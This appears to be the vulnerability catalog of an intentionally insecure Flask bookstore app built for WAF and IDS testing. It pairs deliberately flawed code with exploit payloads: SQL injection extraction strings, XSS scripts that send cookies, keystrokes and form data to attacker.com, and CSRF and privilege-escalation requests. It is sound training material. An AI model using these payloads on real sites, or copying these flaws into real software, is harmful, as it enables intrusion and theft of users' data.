# Danh sách lỗ hổng bảo mật trong VulnBookStore

Tài liệu này mô tả chi tiết các lỗ hổng bảo mật được tích hợp trong ứng dụng VulnBookStore.

## 1. SQL Injection (SQLi)

### 1.1. Tìm kiếm sách (Reflected SQLi)
**Location**: `/search?q=<payload>`

**Vulnerability**: Query string được nối trực tiếp vào SQL query

```python
sql = f"SELECT * FROM books WHERE title LIKE '%{query}%'"
```

**Exploitation**:
```
# Bypass authentication
' OR '1'='1

# Union-based injection
' UNION SELECT NULL,username,password,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users--

# Extract database name
' UNION SELECT NULL,database(),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--

# Extract table names
' UNION SELECT NULL,table_name,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM information_schema.tables WHERE table_schema=database()--
```

### 1.2. Login Form (Authentication Bypass)
**Location**: `/login`

**Vulnerability**: Credentials được nối trực tiếp vào SQL query

```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
```

**Exploitation**:
```
Username: admin'--
Password: anything

Username: ' OR '1'='1'--
Password: anything

Username: admin' OR '1'='1' LIMIT 1--
Password: 
```

### 1.3. Category Filter
**Location**: `/search?category=<id>`

**Vulnerability**: Category ID không được validate

```python
sql += f" AND b.category_id = {category}"
```

**Exploitation**:
```
# Time-based blind SQLi
category=1 AND SLEEP(5)

# Boolean-based blind SQLi
category=1 AND 1=1  (returns results)
category=1 AND 1=2  (no results)
```

## 2. Cross-Site Scripting (XSS)

### 2.1. Reflected XSS in Search
**Location**: `/search?q=<payload>`

**Vulnerability**: Search query reflected without sanitization

```html
Kết quả tìm kiếm cho: <strong>{{ query|safe }}</strong>
```

**Exploitation**:
```html
# Basic XSS
<script>alert('XSS')</script>

# Cookie stealing
<script>document.location='http://attacker.com/steal?c='+document.cookie</script>

# DOM manipulation
<img src=x onerror=alert(document.domain)>

# Event handler
<body onload=alert('XSS')>
```

### 2.2. Stored XSS in Reviews
**Location**: `/book/<id>/review`

**Vulnerability**: Comments stored and displayed without sanitization

```html
<p class="card-text">{{ review.comment|safe }}</p>
```

**Exploitation**:
```html
# Persistent XSS
<script>alert('Stored XSS')</script>

# Keylogger
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/log?key=' + e.key);
});
</script>

# Redirect
<script>window.location='http://malicious-site.com'</script>

# Form hijacking
<script>
document.querySelector('form').addEventListener('submit', function(e) {
    e.preventDefault();
    fetch('http://attacker.com/steal', {
        method: 'POST',
        body: JSON.stringify({data: new FormData(e.target)})
    });
});
</script>
```

## 3. Broken Authentication

### 3.1. Weak Password Policy
**Location**: `/register`

**Vulnerability**: No password strength requirements

- No minimum length
- No complexity requirements
- No password history
- Passwords like "123", "password", "a" are accepted

### 3.2. Plain Text Password Storage
**Location**: Database

**Vulnerability**: Passwords stored in plain text

```sql
INSERT INTO users (username, password, ...) VALUES (%s, %s, ...)
```

**Impact**: 
- Admin can see all passwords: `/admin/users`
- Database breach exposes all passwords
- User profile shows password: `/profile`

### 3.3. No Brute Force Protection
**Location**: `/login`

**Vulnerability**: No rate limiting on login attempts

- Unlimited login attempts
- No account lockout
- No CAPTCHA
- No delay between attempts

### 3.4. Predictable Session IDs
**Location**: Session management

**Vulnerability**: Flask default session management without proper configuration

```python
app.secret_key = 'insecure_secret_key_for_demo'
```

## 4. Insecure Direct Object References (IDOR)

### 4.1. Order Details
**Location**: `/order/<order_id>`

**Vulnerability**: No authorization check

```python
order = execute_query(f"SELECT * FROM orders WHERE id = {order_id}")
# Missing: if order.user_id != session['user_id']: deny
```

**Exploitation**:
```
# Access other users' orders
/order/1
/order/2
/order/3
etc.
```

### 4.2. Cart Item Removal
**Location**: `/cart/remove/<item_id>`

**Vulnerability**: No ownership verification

```python
execute_query(f"DELETE FROM cart_items WHERE id = {item_id}")
# Missing ownership check
```

**Exploitation**:
```
# Remove items from other users' carts
/cart/remove/1
/cart/remove/2
```

### 4.3. Profile Edit
**Location**: `/profile/edit`

**Vulnerability**: Can modify other users via user_id parameter

```python
user_id = request.form.get('user_id', session['user_id'])
# Can inject different user_id
```

**Exploitation**:
```
POST /profile/edit
user_id=1&full_name=Hacked&email=hacked@evil.com
```

## 5. Mass Assignment / Privilege Escalation

### 5.1. Role Modification
**Location**: `/profile/edit`

**Vulnerability**: Can set any field including 'role'

```python
role = request.form.get('role')
if role:
    # No authorization check!
    execute_query(f"UPDATE users SET ... role = '{role}' WHERE id = {user_id}")
```

**Exploitation**:
```
POST /profile/edit
user_id=2&role=admin&full_name=Normal User

# Now user 2 is admin!
```

## 6. Cross-Site Request Forgery (CSRF)

### 6.1. State-Changing Operations via GET
**Location**: Multiple endpoints

**Vulnerability**: No CSRF tokens, dangerous operations via GET

Examples:
```
# Delete book (admin)
GET /admin/books/delete/1

# Remove cart item
GET /cart/remove/1
```

**Exploitation**:
```html
<!-- Attacker's page -->
<img src="http://vulnbookstore:8080/cart/remove/1" />
<img src="http://vulnbookstore:8080/admin/books/delete/5" />
```

### 6.2. Add to Cart without CSRF Protection
**Location**: `/cart/add/<book_id>`

**Vulnerability**: No CSRF token validation

**Exploitation**:
```html
<form action="http://vulnbookstore:8080/cart/add/1" method="POST">
    <input type="hidden" name="quantity" value="100">
</form>
<script>document.forms[0].submit()</script>
```

## 7. Missing Access Control

### 7.1. Admin Panel
**Location**: `/admin/*`

**Vulnerability**: Only checks session, can be bypassed

```python
if 'role' not in session or session.get('role') != 'admin':
    # Weak check - session can be manipulated
```

**Exploitation**:
- Modify session cookie
- Use mass assignment to elevate role
- Session fixation

## 8. Security Misconfiguration

### 8.1. Debug Mode Enabled
```python
app.config['DEBUG'] = True
```

**Impact**:
- Detailed error messages
- Stack traces exposed
- Code disclosure

### 8.2. Hardcoded Credentials
```python
app.secret_key = 'insecure_secret_key_for_demo'

DB_CONFIG = {
    'password': os.environ.get('DB_PASSWORD', 'bookpass123'),
}
```

### 8.3. Verbose Error Messages
**Location**: Throughout application

**Impact**: Information disclosure about:
- Database structure
- File paths
- Technology stack
- Query structure

## 9. Sensitive Data Exposure

### 9.1. Password Visible in Profile
**Location**: `/profile`

```html
<strong>Mật khẩu:</strong> {{ user.password }}
```

### 9.2. Passwords in Admin Panel
**Location**: `/admin/users`

```html
<code class="text-danger">{{ user.password }}</code>
```

### 9.3. No HTTPS Enforcement
- No SSL/TLS
- Credentials transmitted in clear text
- No secure cookie flags

## 10. Insufficient Logging & Monitoring

### 10.1. No Security Event Logging
- Failed login attempts not logged
- SQL injection attempts not logged
- XSS attempts not logged
- No alerting on suspicious activity

### 10.2. No Audit Trail
- No tracking of who changed what
- No order modification history
- No admin action logs

## Mitigation Recommendations

### For Educational/Testing Environment:

1. **Enable WAF**: Route traffic through port 8080 (with WAF) instead of 5000
2. **Monitor Logs**: Check `/var/log/modsecurity/` for attack attempts
3. **Test Rules**: Use payloads from `PAYLOADS.md` to test WAF effectiveness
4. **Adjust Sensitivity**: Modify WAF rules in `waf/modsecurity/rules/`

### For Production (DO NOT USE THIS APP):

If you were to fix these for a real application:

1. **Use Parameterized Queries**: Always use prepared statements
2. **Input Validation**: Validate and sanitize all user input
3. **Output Encoding**: Encode output based on context (HTML, JS, URL)
4. **Hash Passwords**: Use bcrypt/argon2 for password hashing
5. **Implement CSRF Protection**: Use tokens for all state-changing operations
6. **Proper Authorization**: Check permissions for every sensitive operation
7. **Rate Limiting**: Implement rate limiting on authentication
8. **Security Headers**: Add CSP, HSTS, X-Frame-Options, etc.
9. **HTTPS Only**: Enforce TLS for all connections
10. **Logging & Monitoring**: Log security events and set up alerts

## OWASP Top 10 Coverage

This application demonstrates vulnerabilities from OWASP Top 10:

- ✅ A01:2021 – Broken Access Control (IDOR, Missing AuthZ)
- ✅ A02:2021 – Cryptographic Failures (Plain text passwords)
- ✅ A03:2021 – Injection (SQLi)
- ✅ A04:2021 – Insecure Design (Multiple weaknesses)
- ✅ A05:2021 – Security Misconfiguration (Debug mode, hardcoded secrets)
- ✅ A06:2021 – Vulnerable and Outdated Components (Educational - not real)
- ✅ A07:2021 – Identification and Authentication Failures (Weak auth)
- ✅ A08:2021 – Software and Data Integrity Failures (No integrity checks)
- ✅ A09:2021 – Security Logging and Monitoring Failures (Poor logging)
- ✅ A10:2021 – Server-Side Request Forgery (Not implemented but others covered)

## Testing Priority

Recommended testing order for IDS/IPS/WAF evaluation:

1. SQL Injection (High impact)
2. XSS (Common and dangerous)
3. Authentication bypass (Critical)
4. IDOR (Privacy/Data breach)
5. CSRF (Session riding)
6. Privilege escalation (Critical)
